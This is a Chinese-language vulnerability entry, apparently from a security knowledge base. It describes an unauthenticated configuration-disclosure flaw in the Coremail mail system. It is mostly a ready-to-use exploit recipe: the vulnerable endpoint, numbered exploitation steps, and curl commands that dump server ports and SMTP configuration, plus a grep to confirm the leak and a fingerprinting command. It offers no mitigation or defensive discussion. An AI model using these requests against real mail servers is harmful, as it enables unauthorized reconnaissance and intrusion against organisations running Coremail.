---
title: Coremail 邮件系统配置信息泄露漏洞
severity: medium
product: coremail
versions: Coremail
ports: 80, 443
keywords: COREMAIL-INFO-LEAK, info_disclosure, 无需认证, 国产, Coremail, coremail
entry: "访问 /mailsms/s?func=ADMIN:appState&dumpConfig=/ 接口"
verified: false
sources: WgpSec AboutSecurity · Vuln/web/coremail/COREMAIL-INFO-LEAK.md
---

## 指纹

- Coremail
- coremail

## 漏洞描述

Coremail 邮件系统的 `/mailsms/s` 接口存在配置信息泄露漏洞。攻击者可通过 `func=ADMIN:appState&dumpConfig=/` 参数获取服务器端口、SMTP 配置等敏感信息。

## 影响版本

- Coremail 邮件系统

## 前置条件

- 无需认证

## 利用步骤

1. 访问 `/mailsms/s?func=ADMIN:appState&dumpConfig=/` 接口
2. 从响应中获取服务器配置信息

## Payload

```bash
curl -s "http://target/mailsms/s?func=ADMIN:appState&dumpConfig=/"
```

## 验证方法

```bash
curl -s "http://target/mailsms/s?func=ADMIN:appState&dumpConfig=/" | grep -i "smtp\|port\|config"
```

## 指纹确认

```bash
curl -s "http://target/" | grep -i "Coremail"
```

## 参考

- 上游条目：WgpSec AboutSecurity `Vuln/web/coremail/COREMAIL-INFO-LEAK.md`
